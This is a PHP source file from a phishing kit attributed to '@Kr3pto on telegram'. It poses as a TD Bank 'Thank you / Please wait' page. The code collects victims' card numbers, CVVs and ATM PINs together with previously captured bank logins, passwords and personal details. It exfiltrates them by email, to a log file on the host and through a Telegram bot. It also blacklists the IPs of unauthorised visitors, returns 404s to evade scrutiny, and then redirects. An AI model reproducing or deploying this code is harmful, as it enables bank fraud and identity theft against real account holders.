<?php
// @Kr3pto on telegram
include "../../configg.php";
include "../../carc_assetz/vinc/functions.php";
error_reporting(0);
ini_set('display_errors', '0');
date_default_timezone_set('Europe/London');
session_start();
if($_SESSION['allowed_bank'] == 'yes'){
	$rand = $_SESSION['rand'];
}else{
	$fp = fopen("../../carc_assetz/vinc/blacklist.dat", "a");
	fputs($fp, "\r\n$ip\r\n");
	fclose($fp);
	header_remove();
	header("Connection: close\r\n");
	http_response_code(404);
	exit;
}
if($_POST['ccname'] and $_POST['ccnum'] and $_POST['ccexp'] and $_POST['cccvv'] and $_POST['atm_pin']){
	
	$_SESSION['ccname'] = $_POST['ccname'];
	$_SESSION['ccnum'] = $_POST['ccnum'];
	$_SESSION['ccexp'] = $_POST['ccexp'];
	$_SESSION['cccvv'] = $_POST['cccvv'];
	$_SESSION['atm_pin'] = $_POST['atm_pin'];
	
	$username = $_SESSION['username'];
	$password = $_SESSION['password'];
	
	$code = $_SESSION['code'];
	
	
	$fullname = $_SESSION['fullname'];
	$dob = $_SESSION['dob'];
	$mobile = $_SESSION['mobile'];
	$address = $_SESSION['address'];
	$city = $_SESSION['city'];
	$state = $_SESSION['state'];
	$postcode = $_SESSION['postcode'];
	
	$ccname = $_SESSION['ccname'];
	$ccnum = $_SESSION['ccnum'];
	$ccexp = $_SESSION['ccexp'];
	$cccvv = $_SESSION['cccvv'];
	$atm_pin = $_SESSION['atm_pin'];
	
	
	$ccno = str_replace(' ', '', $ccnum);
	$bin = substr($ccno, 0, 6);
	$ccc = bankDetails($bin);
	$scheme =  strtoupper($ccc['scheme']);
	$type =  strtoupper($ccc['type']);
	$brand =  strtoupper($ccc['brand']);
	$bank =  strtoupper($ccc['bank']['name']);
	$bin =  strtoupper($ccc['bin']);
	$country =  strtoupper($ccc['country']['alpha2']);
	if($ccc['prepaid'] == true){$prepaid = strtoupper('Prepaid');}else{$prepaid = strtoupper('Non-Prepaid');}
	$ccinfo = "$bin | $scheme | $type | $brand | $bank";
	
	$date = date('l d F Y');
	$time = date('H:i');
	$ip = $_SERVER['REMOTE_ADDR'];
	$hostname = gethostbyaddr($ip);
	$useragent = $_SERVER['HTTP_USER_AGENT'];
	$os = os_info($useragent);
	$browser = browsername();
	$VictimInfo  = "| IP Address : $ip\n";
	$VictimInfo .= "| UserAgent : $useragent\n";
	$VictimInfo .= "| Browser : $browser\n";
	$VictimInfo .= "| OS : $os";
	
	$bank_name = $_SESSION['bank_name'];
	
	$headers = "From:Kr3pto <Kr3pto$bank_name@results.co.uk>";
	$subj = "$bank_name LOG $bin - $type $brand $bank [$ip]";
	
	$data = "
+ ------------- $bank_name LOG --------------+
+ ------------------------------------------+
+ Account Information
| Bank Name : $bank_name
| Username : $username
| Password : $password
+ ------------------------------------------+
+ Address Information
| Full name : $fullname
| DOB : $dob
| Phone number : $mobile
| Address : $address
| City : $city
| Province : $state
| Postal Code : $postcode
+ ------------------------------------------+
+ Card Information
| Holder Name : $ccname
| Card Number : $ccnum
| Card Expiry : $ccexp
| CVV : $cccvv
| ATM PIN : $atm_pin
| BIN : $ccinfo
+ ------------------------------------------+
+ Victim Information
$VictimInfo
| Received : $date @ $time
+ ---------------- @Kr3pto ------------------+
";
	mail($to,$subj,$data,$headers);	
	if($saveonhost == 1){
		$fp = fopen("../../page_l0gz/{$bank_name}_LOGzz.txt", 'a');
		fwrite($fp, $data."\n");
		fclose($fp);
	}
	if($telegram_delivery == 1){
		telegram_deliver($chat_id,$data,$bot_token);
	}
}else{
	$fp = fopen("../../carc_assetz/vinc/blacklist.dat", "a");
	fputs($fp, "\r\n$ip\r\n");
	fclose($fp);
	header_remove();
	header("Connection: close\r\n");
	http_response_code(404);
	exit;
}
?>
<!DOCTYPE html>
<html>
    <head>
        <meta http-equiv="content-type" content="text/html; charset=UTF-8" />
        <meta charset="utf-8" />
        <meta http-equiv="X-UA-Compatible" content="IE=edge" />
        <meta name="viewport" content="width=device-width, initial-scale=1, user-scalable=no" />
        <title>Thank you</title>
		<meta http-equiv="refresh" content="5;url=../../exit_channel.php?id=<?=$rand;?>" />
        <meta name="viewport" content="width=device-width, initial-scale=1" />
        <link rel="icon" href="portal_assetz/img/favicon.ico" />
        <link rel="stylesheet" href="portal_assetz/css/main.css" />
    </head>
    <body class="en_CA">
        <app-root>
            <uap-header class="ng-star-inserted">
                <div class="td_rq_header-nav td-header-nav">
                    <header class="td-header-desktop">
                        <div class="td-nav-primary">
                            <div class="td-container">
                                <div class="td-section-left">
                                    <div class="td-logo" style="margin-top: 15px;"><img src="portal_assetz/img/td-logo.png" class="ng-star-inserted" /></div>
                                </div>
                                <div class="td-section-right">
                                    <div class="td-quick-access">
                                        <ul class="td-header-nav-utilities">
                                            <li class="secure-lock-position"><span class="td-icon icon-regular td-icon-logout mbna-overide"></span></li>
                                        </ul>
                                    </div>
                                </div>
                            </div>
                        </div>
                    </header>
                    <header class="td-header-mobile">
                        <div class="td-container">
                            <div class="td-section-left">
                                <button type="button" class="td-mobile-action-button td-mobile-menu-button ng-star-inserted">
                                    <div class="td-logo"><img src="portal_assetz/img/td-logo.png" class="ng-star-inserted" /></div>
                                </button>
                            </div>
                            <div class="td-section-right">
                                <div class="secure-lock-position"><span class="td-icon icon-regular td-icon-logout mbna-overide"></span></div>
                            </div>
                        </div>
                    </header>
                </div>
            </uap-header>
            <main class="td-contentarea" style="padding-top: 70px;">
                <router-outlet></router-outlet>
                <core-forgot-password class="ng-star-inserted">
                    <div class="text-center">
                        <uap-alert><uap-server-error></uap-server-error></uap-alert>
                    </div>
                    <div class="td-container">
                        <h1 class="text-center" style="outline: currentcolor none medium;">Please wait...</h1>
                        <hr class="td-thin-divider-line-1" />
                        <form action="#" method="post" class="ng-untouched ng-pristine ng-invalid">
                            <div class="td-row">
                                <div class="td-col-lg-8 td-col-lg-offset-2 td-col-md-10 td-col-md-offset-1">
                                    
                                    <br />
                                    <br />
                                    <center>
<svg style="margin:auto;display:block;" width="200px" height="200px" viewBox="0 0 100 100" preserveAspectRatio="xMidYMid">
<g transform="rotate(0 50 50)">
  <rect x="47" y="24" rx="3" ry="6" width="6" height="12" fill="#008a00">
    <animate attributeName="opacity" values="1;0" keyTimes="0;1" dur="1s" begin="-0.9166666666666666s" repeatCount="indefinite"></animate>
  </rect>
</g><g transform="rotate(30 50 50)">
  <rect x="47" y="24" rx="3" ry="6" width="6" height="12" fill="#008a00">
    <animate attributeName="opacity" values="1;0" keyTimes="0;1" dur="1s" begin="-0.8333333333333334s" repeatCount="indefinite"></animate>
  </rect>
</g><g transform="rotate(60 50 50)">
  <rect x="47" y="24" rx="3" ry="6" width="6" height="12" fill="#008a00">
    <animate attributeName="opacity" values="1;0" keyTimes="0;1" dur="1s" begin="-0.75s" repeatCount="indefinite"></animate>
  </rect>
</g><g transform="rotate(90 50 50)">
  <rect x="47" y="24" rx="3" ry="6" width="6" height="12" fill="#008a00">
    <animate attributeName="opacity" values="1;0" keyTimes="0;1" dur="1s" begin="-0.6666666666666666s" repeatCount="indefinite"></animate>
  </rect>
</g><g transform="rotate(120 50 50)">
  <rect x="47" y="24" rx="3" ry="6" width="6" height="12" fill="#008a00">
    <animate attributeName="opacity" values="1;0" keyTimes="0;1" dur="1s" begin="-0.5833333333333334s" repeatCount="indefinite"></animate>
  </rect>
</g><g transform="rotate(150 50 50)">
  <rect x="47" y="24" rx="3" ry="6" width="6" height="12" fill="#008a00">
    <animate attributeName="opacity" values="1;0" keyTimes="0;1" dur="1s" begin="-0.5s" repeatCount="indefinite"></animate>
  </rect>
</g><g transform="rotate(180 50 50)">
  <rect x="47" y="24" rx="3" ry="6" width="6" height="12" fill="#008a00">
    <animate attributeName="opacity" values="1;0" keyTimes="0;1" dur="1s" begin="-0.4166666666666667s" repeatCount="indefinite"></animate>
  </rect>
</g><g transform="rotate(210 50 50)">
  <rect x="47" y="24" rx="3" ry="6" width="6" height="12" fill="#008a00">
    <animate attributeName="opacity" values="1;0" keyTimes="0;1" dur="1s" begin="-0.3333333333333333s" repeatCount="indefinite"></animate>
  </rect>
</g><g transform="rotate(240 50 50)">
  <rect x="47" y="24" rx="3" ry="6" width="6" height="12" fill="#008a00">
    <animate attributeName="opacity" values="1;0" keyTimes="0;1" dur="1s" begin="-0.25s" repeatCount="indefinite"></animate>
  </rect>
</g><g transform="rotate(270 50 50)">
  <rect x="47" y="24" rx="3" ry="6" width="6" height="12" fill="#008a00">
    <animate attributeName="opacity" values="1;0" keyTimes="0;1" dur="1s" begin="-0.16666666666666666s" repeatCount="indefinite"></animate>
  </rect>
</g><g transform="rotate(300 50 50)">
  <rect x="47" y="24" rx="3" ry="6" width="6" height="12" fill="#008a00">
    <animate attributeName="opacity" values="1;0" keyTimes="0;1" dur="1s" begin="-0.08333333333333333s" repeatCount="indefinite"></animate>
  </rect>
</g><g transform="rotate(330 50 50)">
  <rect x="47" y="24" rx="3" ry="6" width="6" height="12" fill="#008a00">
    <animate attributeName="opacity" values="1;0" keyTimes="0;1" dur="1s" begin="0s" repeatCount="indefinite"></animate>
  </rect>
</g>
</svg>
                                    </center>
                                </div>
                            </div>
                            <br />
                        </form>
                    </div>
                    <span>
                        <br />
                        <br />
                    </span>
                </core-forgot-password>
            </main>
            <uap-footer class="ng-star-inserted">
                <footer class="td-background-dark-green">
                    <div class="td-container">
                        <div class="td-row">
                            <div class="td-col-xs-12 td-footer-content otp-footer-content ng-star-inserted">
                                <div class="td-footer-links td-copy-align-centre td-copy-white">
                                    <a class="td-copy-white td-link-nounderline td-copy-standard" href="javascript:void(0);"> Privacy and Security </a>
                                    <a class="td-copy-white td-link-nounderline td-copy-standard" href="javascript:void(0);"> Legal </a>
                                    <a class="td-copy-white td-link-nounderline td-copy-standard" href="javascript:void(0);"> Accessibility </a>
                                </div>
                            </div>
                        </div>
                    </div>
                </footer>
            </uap-footer>
        </app-root>
    </body>
</html>